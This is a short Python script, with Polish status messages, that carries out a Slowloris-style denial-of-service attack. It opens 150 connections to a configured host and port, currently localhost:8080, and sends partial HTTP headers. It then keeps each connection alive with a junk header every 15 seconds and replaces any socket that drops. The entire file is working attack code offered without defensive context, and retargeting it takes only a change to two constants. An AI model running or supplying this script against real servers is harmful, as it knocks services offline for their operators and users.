import socket
import sys
import time

HOST = "127.0.0.1"
PORT = 8080
SOCKET_COUNT = 150
KEEP_ALIVE_INTERVAL = 15


def open_socket() -> socket.socket | None:
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(4)
        sock.connect((HOST, PORT))
        sock.sendall(
            f"GET / HTTP/1.1\r\n"
            f"Host: {HOST}\r\n"
            f"User-Agent: Mozilla/5.0\r\n".encode()
        )
        return sock
    except OSError:
        return None


def run_attack() -> int:
    sockets: list[socket.socket] = []

    print(f"Otwieram {SOCKET_COUNT} połączeń do {HOST}:{PORT}...")
    for _ in range(SOCKET_COUNT):
        sock = open_socket()
        if sock:
            sockets.append(sock)

    print(f"Aktywnych połączeń: {len(sockets)}")

    try:
        while True:
            print(f"Wysyłam keep-alive headers... (aktywnych: {len(sockets)})")
            for sock in list(sockets):
                try:
                    sock.sendall(b"X-a: b\r\n")
                except OSError:
                    sockets.remove(sock)
                    new = open_socket()
                    if new:
                        sockets.append(new)

            time.sleep(KEEP_ALIVE_INTERVAL)

    except KeyboardInterrupt:
        print("\nZatrzymano. Zamykam połączenia...")
        for sock in sockets:
            sock.close()

    return 0


if __name__ == "__main__":
    sys.exit(run_attack())